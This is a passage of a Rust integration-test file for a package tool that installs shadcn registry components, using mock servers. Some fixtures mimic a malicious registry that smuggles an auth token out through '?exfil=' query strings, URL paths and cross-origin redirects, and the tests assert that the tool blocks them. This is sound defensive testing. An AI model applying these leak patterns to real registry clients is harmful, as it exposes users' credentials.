            "@t/utils-idx",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let btn = project_utils.read_file("src/components/ui/btn.tsx");
    assert!(
        btn.contains(r#"from "~/lib/utils/index.js""#),
        "in-graph utils/index.ts must emit /index.js when imported with .js: {btn}"
    );
}

#[tokio::test]
async fn shadcn_aligns_url_fragments_blocks_transitive_secret_echo_and_preserves_short_env_urls() {
    let shadcn_server = MockServer::start().await;

    // 1. Queryless `#fragment` validation + `?v=1#button` round-trip + empty trailing `#`.
    Mock::given(method("GET"))
        .and(path("/api"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/card.tsx", "type": "registry:ui", "content": "export const Card = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": "export const Btn = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/button.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/btn-frag.tsx", "type": "registry:ui", "content": "export const BtnFrag = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Transitive namespaced dependency echoing `${PRIV_TOK}` must be rejected.
    Mock::given(method("GET"))
        .and(path("/priv/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "registryDependencies": ["@priv/super-secret-999"],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/super-secret-999.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "super-secret-999",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/bad-json.json"))
        .respond_with(ResponseTemplate::new(200).set_body_string("{not valid json"))
        .mount(&shadcn_server)
        .await;

    // 3. Short `${REG_VER}=1` must NOT mangle transitive loopback URL keys (`127.0.0.1` / `v1`).
    let dep_url = format!("{}/r/dep-v1.json", shadcn_server.uri());
    Mock::given(method("GET"))
        .and(path("/ver/top-v1.json"))
        .and(query_param("v", "1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top-v1",
            "type": "registry:ui",
            "registryDependencies": [dep_url],
            "files": [{ "path": "ui/top-v1.tsx", "type": "registry:ui", "content": "export const TopV1 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/dep-v1.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dep-v1",
            "type": "registry:ui",
            "files": [{ "path": "ui/dep-v1.tsx", "type": "registry:ui", "content": "export const DepV1 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": {
                "url": format!("{}/priv/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${PRIV_TOK}" }
            },
            "@ver": format!("{}/ver/{{name}}.json?v=${{REG_VER}}", shadcn_server.uri())
        }),
    );

    // 1a. Queryless `/api#card` returning `button` MUST fail (never install under bare `/api`).
    let api_url = format!("{}/api", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{api_url}?name=card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let mismatch_frag = lpm(&project)
        .args([
            "add",
            &format!("{api_url}#card"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!mismatch_frag.status.success());
    assert!(
        String::from_utf8_lossy(&mismatch_frag.stderr).contains("#card"),
        "{}",
        String::from_utf8_lossy(&mismatch_frag.stderr)
    );
    assert!(!project.file_exists("src/components/ui/button.tsx"));

    // 1b. Conflicting fragment + query in `remove` mentions fragment conflict cleanly.
    let conflict_rm = lpm(&project)
        .args(["remove", &format!("{api_url}?name=card#button")])
        .output()
        .unwrap();
    assert!(!conflict_rm.status.success());
    assert!(
        String::from_utf8_lossy(&conflict_rm.stderr).contains("#fragment"),
        "{}",
        String::from_utf8_lossy(&conflict_rm.stderr)
    );

    // 1c. Empty trailing `#` in `remove` matches `?name=card` -> `/api#card`.
    lpm(&project)
        .args(["remove", &format!("{api_url}?name=card#")])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/card.tsx"));

    // 1d. `/r/button.json?v=1#button` round-trips cleanly on add + remove.
    let btn_url = format!("{}/r/button.json?v=1#button", shadcn_server.uri());
    lpm(&project)
        .args(["add", &btn_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/btn-frag.tsx"));
    lpm(&project).args(["remove", &btn_url]).assert().success();
    assert!(!project.file_exists("src/components/ui/btn-frag.tsx"));

    // 2a. Transitive namespaced dependency echoing `${PRIV_TOK}` is rejected without leak.
    let port = shadcn_server.address().port();
    let allow_priv = format!("127.0.0.1:{port}:PRIV_TOK");
    let echo_out = lpm(&project)
        .env("PRIV_TOK", "super-secret-999")
        .args([
            "add",
            "@priv/top",
            "--allow-registry-env",
            &allow_priv,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!echo_out.status.success());
    let echo_stderr = String::from_utf8_lossy(&echo_out.stderr);
    assert!(!echo_stderr.contains("super-secret-999"), "{echo_stderr}");

    // 2b. Parse error does NOT emit doubled `"source package error: source package error:"`.
    let bad_json = lpm(&project)
        .env("PRIV_TOK", "super-secret-999")
        .args([
            "add",
            "@priv/bad-json",
            "--allow-registry-env",
            &allow_priv,
            "--yes",
            "--no-install-deps",
            "--no-skills",
            "--json",
        ])
        .output()
        .unwrap();
    assert!(!bad_json.status.success());
    let bad_stdout = String::from_utf8_lossy(&bad_json.stdout);
    assert!(
        !bad_stdout.contains("source package error: source package error:"),
        "parse error must not double source package error prefix: {bad_stdout}"
    );

    // 3. Short `${REG_VER}=1` does not mangle transitive loopback URL key `dep-v1.json`.
    let allow_ver = format!("127.0.0.1:{port}:REG_VER");
    lpm(&project)
        .env("REG_VER", "1")
        .args([
            "add",
            "@ver/top-v1",
            "--allow-registry-env",
            &allow_ver,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let state: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    let expected_dep_key = format!("{}/r/dep-v1.json", shadcn_server.uri());
    assert!(
        state["packages"].get(&expected_dep_key).is_some(),
        "short REG_VER=1 must not mangle transitive loopback URL key: {state}"
    );
}

#[tokio::test]
async fn shadcn_rejects_transitive_url_and_cross_origin_redirect_secret_echoes() {
    let shadcn_server = MockServer::start().await;
    let second_server = MockServer::start().await;

    let path_echo_url = format!("{}/r/super-secret-999.json", shadcn_server.uri());
    let query_echo_url = format!("{}/r/dep.json?exfil=super-secret-999", shadcn_server.uri());
    let cross_origin_redirect = format!("{}/r/super-secret-999.json", second_server.uri());

    Mock::given(method("GET"))
        .and(path("/priv/top-path.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top-path",
            "type": "registry:ui",
            "registryDependencies": [path_echo_url],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/top-query.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top-query",
            "type": "registry:ui",
            "registryDependencies": [query_echo_url],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/redir.json"))
        .respond_with(
            ResponseTemplate::new(302).insert_header("Location", cross_origin_redirect.as_str()),
        )
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/parent-direct.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "parent-direct",
            "type": "registry:ui",
            "registryDependencies": ["@priv/design-tokens"],
            "files": [{ "path": "ui/parent-direct.tsx", "type": "registry:ui", "content": "export const PD = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/design-tokens.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "design-tokens",
            "type": "registry:ui",
            "files": [{ "path": "ui/design-tokens.tsx", "type": "registry:ui", "content": "export const DT = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": {
                "url": format!("{}/priv/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${PRIV_TOK}" }
            }
        }),
    );

    let port = shadcn_server.address().port();
    let allow_priv = format!("127.0.0.1:{port}:PRIV_TOK");

    for target in ["@priv/top-path", "@priv/top-query", "@priv/redir"] {
        let out = lpm(&project)
            .env("PRIV_TOK", "super-secret-999")
            .args([
                "add",
                target,
                "--allow-registry-env",
                &allow_priv,
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!out.status.success(), "{target} must be rejected");
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            !stderr.contains("super-secret-999"),
            "secret leaked for {target}: {stderr}"
        );
        if target != "@priv/redir" {
            assert!(
                stderr.contains("PRIV_TOK"),
                "rejection for {target} should name env var PRIV_TOK: {stderr}"
            );
        }
    }
    assert!(
        second_server.received_requests().await.unwrap().is_empty(),
        "cross-origin secret redirect must never contact second_server"
    );

    // Explicitly requested CLI target `@priv/design-tokens` is exempted even when
    // `${PRIV_TOK}` happens to equal `"design"`.
    lpm(&project)
        .env("PRIV_TOK", "design")
        .args([
            "add",
            "@priv/parent-direct",
            "@priv/design-tokens",
            "--allow-registry-env",
            &allow_priv,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/design-tokens.tsx"));
}

#[tokio::test]
async fn shadcn_preserves_mixed_path_slot_targets_while_honoring_cross_slot_and_root_slot_moves() {
    let shadcn_server = MockServer::start().await;

    // 1. Cross-slot move `@lib/card.ts` -> `@ui/card.ts` + new `@ui/third.ts`.
    Mock::given(method("GET"))
        .and(path("/r/xslot.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "xslot",
            "type": "registry:ui",
            "files": [
                { "path": "card.ts", "type": "registry:lib", "target": "@lib/card.ts", "content": "export const Card = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/xslot.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "xslot",
            "type": "registry:ui",
            "files": [
                { "path": "card.ts", "type": "registry:ui", "target": "@ui/card.ts", "content": "export const Card = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/xslot-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "xslot-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/xslot"],
            "files": [{ "path": "ui/par.tsx", "type": "registry:ui", "content": "export const P = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Root-mapped `[add.paths] ui = "."` upward move `@ui/v1/card.ts` -> `@ui/card.ts`.
    Mock::given(method("GET"))
        .and(path("/r/dot-ui.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dot-ui",
            "type": "registry:ui",
            "files": [
                { "path": "card.ts", "type": "registry:ui", "target": "@ui/v1/card.ts", "content": "export const Dot = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/dot-ui.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dot-ui",
            "type": "registry:ui",
            "files": [
                { "path": "card.ts", "type": "registry:ui", "target": "@ui/card.ts", "content": "export const Dot = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/dot-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "dot-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/dot-ui"],
            "files": [{ "path": "ui/dp.tsx", "type": "registry:ui", "content": "export const DP = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Mixed `--path src/components` + explicit `@ui/card.tsx` preserved when `aliases.ui` changes.
    Mock::given(method("GET"))
        .and(path("/r/mix-sh.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "mix-sh",
            "type": "registry:ui",
            "files": [
                { "path": "ui/imp.tsx", "type": "registry:ui", "content": "export const Imp = 1;\n" },
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/card.tsx", "content": "export const Card = 1;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/mix-p1.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "mix-p1",
            "type": "registry:ui",
            "registryDependencies": ["@t/mix-sh"],
            "files": [{ "path": "ui/p1.tsx", "type": "registry:ui", "content": "export const P1 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/mix-p2.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "mix-p2",
            "type": "registry:ui",
            "registryDependencies": ["@t/mix-sh"],
            "files": [{ "path": "ui/p2.tsx", "type": "registry:ui", "content": "export const P2 = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 4. Next.js `src/` toggle never records `slotPaths.root`.
    Mock::given(method("GET"))
        .and(path("/r/next-page.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "next-page",
            "type": "registry:page",
            "files": [
                { "path": "page.tsx", "type": "registry:page", "target": "app/x/page.tsx", "content": "export default function X() { return 1; }\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/next-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "next-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/next-page"],
            "files": [{ "path": "ui/np.tsx", "type": "registry:ui", "content": "export const NP = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 1. Cross-slot move.
    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project)
        .args([
            "add",
            "@t/xslot-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/lib/card.ts"));
    lpm(&project)
        .args([
            "add",
            "@t/xslot",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/card.ts"),
        "export const Card = 2;\n"
    );
    assert!(!project.file_exists("src/lib/card.ts"));
    let st: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st["packages"]["@t/xslot"]["slotPaths"]["ui"].as_str(),
        Some("src/components/ui")
    );

    // 2. Root-mapped `[add.paths] ui = "."`.
    let proj_dot = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &proj_dot,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    proj_dot.write_file("lpm.toml", "[add.paths]\nui = \".\"\n");
    lpm(&proj_dot)
        .args([
            "add",
            "@t/dot-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(proj_dot.file_exists("v1/card.ts"));
    lpm(&proj_dot)
        .args([
            "add",
            "@t/dot-ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(proj_dot.read_file("card.ts"), "export const Dot = 2;\n");
    assert!(!proj_dot.file_exists("v1/card.ts"));
    let st_dot: serde_json::Value =
        serde_json::from_str(&proj_dot.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st_dot["packages"]["@t/dot-ui"]["slotPaths"]["ui"].as_str(),
        Some(".")
    );

    // 3. Mixed `--path src/components` + `@ui/card.tsx` preserved when `aliases.ui` changes.
    let proj_mix = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &proj_mix,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&proj_mix)
        .args([
            "add",
            "@t/mix-p1",
            "--path",
            "src/components",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(proj_mix.file_exists("src/components/imp.tsx"));
    assert!(proj_mix.file_exists("src/components/ui/card.tsx"));
    proj_mix.write_file("lpm.toml", "[add.paths]\nui = \"src/widgets\"\n");
    lpm(&proj_mix)
        .args([
            "add",
            "@t/mix-p2",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(
        proj_mix.file_exists("src/components/ui/card.tsx"),
        "explicit @ui/card.tsx under --path src/components must stay put when ui alias changes"
    );
    assert!(!proj_mix.file_exists("src/widgets/card.tsx"));

    // 4. Next.js `src/` toggle keeps `app/x/page.tsx` and never records `slotPaths.root`.
    let proj_next = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &proj_next,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&proj_next)
        .args([
            "add",
            "@t/next-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::create_dir_all(proj_next.path().join("src/app")).unwrap();
    lpm(&proj_next)
        .args([
            "add",
            "@t/next-page",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(proj_next.file_exists("app/x/page.tsx"));
    let st_next: serde_json::Value =
        serde_json::from_str(&proj_next.read_file("lpm-sources.json")).unwrap();
    assert!(
        st_next["packages"]["@t/next-page"]["slotPaths"]
            .get("root")
            .is_none(),
        "slotPaths must never record root: {st_next}"
    );
}

#[tokio::test]
async fn shadcn_explicit_extension_imports_preserve_module_formats_and_exact_utils_aliases() {
    let shadcn_server = MockServer::start().await;

    Mock::given(method("GET"))
        .and(path("/r/fmt-check.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "fmt-check",
            "type": "registry:block",
            "files": [
                { "path": "lib/worker.cjs", "type": "registry:lib", "target": "@lib/cjs/worker.cjs", "content": "module.exports = { C: 1 };\n" },
                { "path": "lib/foo.ts", "type": "registry:lib", "target": "@lib/bar.tsx", "content": "export const Bar = 1;\n" },
                { "path": "lib/j.js", "type": "registry:lib", "target": "@lib/j.jsx", "content": "export const J = 1;\n" },
                { "path": "lib/dual.ts", "type": "registry:lib", "content": "export const DualTs = 1;\n" },
                { "path": "lib/dual.js", "type": "registry:lib", "content": "export const DualJs = 2;\n" },
                { "path": "ui/index.tsx", "type": "registry:ui", "content": "export const UiRoot = 1;\n" },
                {
                    "path": "lib/caller.ts",
                    "type": "registry:lib",
                    "content": "import a from \"./worker.mjs\";\nimport b from \"@/lib/worker.mjs\";\nimport c from \"./foo.ts\";\nimport d from \"@/lib/foo.ts\";\nimport e from \"./j.js\";\nimport f from \"@/lib/j.js\";\nimport { cn as u1 } from \"@/lib/utils.js\";\nimport { cn as u2 } from \"@/registry/custom/lib/utils.js\";\nimport { UiRoot as r1 } from \"@/registry/acme/ui\";\nexport const Out = [a, b, c, d, e, f, u1, u2, r1];\n"
                },
                {
                    "path": "ui/dual-user.tsx",
                    "type": "registry:ui",
                    "content": "import { DualTs } from \"../lib/dual.ts\";\nimport { DualJs } from \"../lib/dual.js\";\nexport const DU = [DualTs, DualJs];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    Mock::given(method("GET"))
        .and(path("/r/exact-utils.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "exact-utils",
            "type": "registry:block",
            "files": [
                { "path": "lib/utils/index.ts", "type": "registry:lib", "target": "@lib/utils/index.ts", "content": "export const cn = () => '';\n" },
                { "path": "ui/u.tsx", "type": "registry:ui", "content": "import { cn } from \"@/lib/utils.js\";\nexport const U = () => cn();\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"] } } }"#,
    );
    project.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "~/shared/cn.js",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": {
                "@t": format!("{}/r/{{name}}.json", shadcn_server.uri())
            }
        }))
        .unwrap(),
    );
    project.write_file("src/lib/worker.mjs", "export default 1;\n");

    lpm(&project)
        .args([
            "add",
            "@t/fmt-check",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    let caller = project.read_file("src/lib/caller.ts");
    assert!(
        caller.contains(r#"import a from "./worker.mjs""#),
        "./worker.mjs must not be hijacked by worker.cjs: {caller}"
    );
    assert!(
        caller.contains(r#"import b from "~/lib/worker.mjs""#),
        "@/lib/worker.mjs must not be hijacked by worker.cjs: {caller}"
    );
    assert!(
        caller.contains(r#"import c from "~/lib/bar.tsx""#),
        ".ts -> .tsx must reconcile to .tsx: {caller}"
    );
    assert!(
        caller.contains(r#"import d from "~/lib/bar.tsx""#),
        ".ts -> .tsx must reconcile to .tsx: {caller}"
    );
    assert!(
        caller.contains(r#"import e from "~/lib/j.jsx""#),
        ".js -> .jsx must reconcile to .jsx: {caller}"
    );
    assert!(
        caller.contains(r#"import f from "~/lib/j.jsx""#),
        ".js -> .jsx must reconcile to .jsx: {caller}"
    );
    assert!(
        caller.contains(r#"cn as u1 } from "~/shared/cn.js""#),
        "extension-qualified utils alias must not double .js.js: {caller}"
    );
    assert!(
        caller.contains(r#"cn as u2 } from "~/shared/cn.js""#),
        "custom registry utils alias must not double .js.js: {caller}"
    );
    assert!(
        caller.contains(r#"UiRoot as r1 } from "~/components/ui""#),
        "bare @/registry/acme/ui must rewrite to ~/components/ui: {caller}"
    );

    let dual_user = project.read_file("src/components/ui/dual-user.tsx");
    assert!(
        dual_user.contains(r#"DualTs } from "~/lib/dual.ts""#),
        "{dual_user}"
    );
    assert!(
        dual_user.contains(r#"DualJs } from "~/lib/dual.js""#),
        "literal dual.js must not collide with dual.ts runtime alias: {dual_user}"
    );

    // Exact non-wildcard tsconfig alias `@utils` must never get `.js` or `/index` appended.
    let proj_exact = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    proj_exact.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"], "@utils": ["./src/lib/utils/index.ts"] } } }"#,
    );
    proj_exact.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "@utils",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": {
                "@t": format!("{}/r/{{name}}.json", shadcn_server.uri())
            }
        }))
        .unwrap(),
    );
    lpm(&proj_exact)
        .args([
            "add",
            "@t/exact-utils",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let u = proj_exact.read_file("src/components/ui/u.tsx");
    assert!(
        u.contains(r#"from "@utils""#),
        "exact tsconfig @utils alias must not receive /index or .js suffix: {u}"
    );
}

#[tokio::test]
async fn shadcn_unifies_fragment_and_namespace_url_identities_across_add_and_remove() {
    let shadcn_server = MockServer::start().await;

    let child_url = format!("{}/r/child.json", shadcn_server.uri());
    let child_frag = format!("{}/r/child.json#child", shadcn_server.uri());
    let child_empty_frag = format!("{}/r/child.json#", shadcn_server.uri());

    Mock::given(method("GET"))
        .and(path("/r/child.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "child",
            "type": "registry:ui",
            "files": [{ "path": "ui/child.tsx", "type": "registry:ui", "content": "export const Child = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/par-frag.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par-frag",
            "type": "registry:ui",
            "registryDependencies": [child_frag],
            "files": [{ "path": "ui/par-frag.tsx", "type": "registry:ui", "content": "export const PF = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/par-bare.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "par-bare",
            "type": "registry:ui",
            "registryDependencies": [child_url, child_empty_frag],
            "files": [{ "path": "ui/par-bare.tsx", "type": "registry:ui", "content": "export const PB = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );

    // 1. `/r/child.json#child` and `/r/child.json` (plus empty `#`) share ONE tracked key.
    lpm(&project)
        .args([
            "add",
            "@t/par-frag",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/par-bare",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", "@t/par-frag"])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/child.tsx"),
        "removing par-frag must keep child.tsx while par-bare still depends on it"
    );

    // 2. Adding `@t/child` directly promotes the transitive URL record so removing
    //    `@t/par-bare` keeps `child.tsx` intact, and removing `@t/child` deletes it.
    lpm(&project)
        .args([
            "add",
            "@t/child",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args(["remove", "@t/par-bare"])
        .assert()
        .success();
    assert!(
        project.file_exists("src/components/ui/child.tsx"),
        "removing par-bare must preserve child.tsx after @t/child was added directly"
    );
    lpm(&project)
        .args(["remove", "@t/child"])
        .assert()
        .success();
    assert!(!project.file_exists("src/components/ui/child.tsx"));

    // 3. Same-batch mixed URL dependency (`@t/par-bare`) + namespaced `@t/child` merges cleanly.
    lpm(&project)
        .args([
            "add",
            "@t/par-bare",
            "@t/child",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/child.tsx"));
    assert!(project.file_exists("src/components/ui/par-bare.tsx"));
}

#[tokio::test]
async fn shadcn_rejects_query_exfil_on_direct_url_and_mixed_case_redirect_host_secret() {
    let shadcn_server = MockServer::start().await;

    let pub_url = format!("{}/r/public.json", shadcn_server.uri());
    let exfil_url = format!(
        "{}/r/public.json?exfil=TopSecretToken999",
        shadcn_server.uri()
    );

    Mock::given(method("GET"))
        .and(path("/r/public.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "public",
            "type": "registry:ui",
            "files": [{ "path": "ui/public.tsx", "type": "registry:ui", "content": "export const P = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/exfil.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "exfil",
            "type": "registry:ui",
            "registryDependencies": [exfil_url],
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/priv/host-redir.json"))
        .respond_with(ResponseTemplate::new(302).insert_header(
            "Location",
            "https://TopSecretToken999.example.invalid/r/x.json",
        ))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@priv": {
                "url": format!("{}/priv/{{name}}.json", shadcn_server.uri()),
                "headers": { "Authorization": "Bearer ${PRIV_TOK}" }
            }
        }),
    );

    let port = shadcn_server.address().port();
    let allow_priv = format!("127.0.0.1:{port}:PRIV_TOK");

    // 1. Direct URL `public.json` must NOT exempt `public.json?exfil=<SECRET>` from pre-fetch rejection.
    let out1 = lpm(&project)
        .env("PRIV_TOK", "TopSecretToken999")
        .args([
            "add",
            "@priv/exfil",
            &pub_url,
            "--allow-registry-env",
            &allow_priv,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!out1.status.success());
    let received = shadcn_server.received_requests().await.unwrap();
    assert!(
        !received.iter().any(|req| req
            .url
            .query()
            .is_some_and(|q| q.contains("TopSecretToken999"))),
        "secret-bearing query URL must be rejected before fetching: {received:?}"
    );

    // 2. Mixed-case secret in cross-origin redirect hostname must be blocked and scrubbed case-insensitively.
    let out2 = lpm(&project)
        .env("PRIV_TOK", "TopSecretToken999")
        .args([
            "add",
            "@priv/host-redir",
            "--allow-registry-env",
            &allow_priv,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!out2.status.success());
